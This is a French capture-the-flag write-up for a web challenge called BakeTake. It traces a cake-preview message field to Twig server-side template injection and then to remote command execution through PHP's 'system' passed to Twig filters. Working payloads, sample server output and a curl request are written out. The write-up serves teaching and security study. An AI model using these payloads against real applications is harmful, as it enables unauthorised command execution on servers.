---
title: "BakeTake — SSTI Twig vers RCE"
category: "Web"
difficulty: "Easy"
ctf: "HackTheWeb 2026"
competition: hacktheweb-2026
date: 2026-12-05
points: 100
tags:
  - ssti
  - twig
  - php
  - rce
  - webverselabs
summary: "Le champ message de l'aperçu de gâteau est injecté dans la source d'un template Twig (PHP) : SSTI, puis RCE via le filtre Twig qui accepte un callable PHP."
lang: fr
---

*HackTheWeb CTF 2026 (WebverseLabs × Peshawar Pentesters) — write-up individuel, joué sous le pseudo **r0r0**. Flags volontairement masqués (`WEBVERSE{REDACTED}`).*

## Briefing

> BakeTake is a French patisserie that pipes a message of your choosing across a celebration cake. Design a cake, type the message, and the site shows a live preview of exactly how it will read. **Take a close look at how it builds that "Your cake will say..." preview.**

L'indice pointe vers la **façon dont l'aperçu est construit** : un message utilisateur réinjecté dans le rendu côté serveur = **Server-Side Template Injection (SSTI)**.

## Recon

- Backend **PHP** (`index.php`, `order.php`, `preview.php`).
- `/order.php` : formulaire `POST /preview.php` avec les champs `cake`, `size`, `flavor`, `occasion`, **`message`**.
- La réponse rend `Your cake will say: <message>` — candidat SSTI.

### Détection du moteur

```
message=HELLO       -> Your cake will say: HELLO
message={{7*7}}     -> Your cake will say: 49        # SSTI
message={{7*"7"}}   -> Your cake will say: 49        # Twig (Jinja2 donnerait 7777777)
message=${7*7}      -> ${7*7}       (pas d'évaluation)
```

`{{7*7}}` est évalué, et `7*"7" == 49` (coercition numérique) : le moteur est **Twig** (PHP).

## Exploitation

Twig expose les filtres `filter` / `map`, qui acceptent un **callable PHP** — on y passe `system` :

```twig
{{ ["id"] | filter("system") | join }}
```

Réponse :

```
Your cake will say: uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

RCE confirmée en tant que `www-data`. Lecture du flag :

```twig
{{ ["cat /flag.txt"] | filter("system") | join }}
```

```
Your cake will say: WEBVERSE{REDACTED}
```

Requête curl type :

```bash
curl -sk https://<host>/preview.php \
  --data 'cake=1&size=1&flavor=1&occasion=1' \
  --data-urlencode 'message={{["cat /flag.txt"]|filter("system")|join}}'
```

Autres payloads Twig utiles :

```twig
{{ ["id"]|map("system")|join }}             # map -> callable
{{ ["id",0]|reduce((c,x)=>system(x)) }}     # reduce
```

## Récapitulatif

**Chaîne :** champ `message` de `/preview.php` → injecté dans la source d'un **template Twig (PHP)** → **SSTI** → `{{ ["cmd"]|filter("system")|join }}` exécute un callable PHP → **RCE** en tant que `www-data` → `cat /flag.txt`.
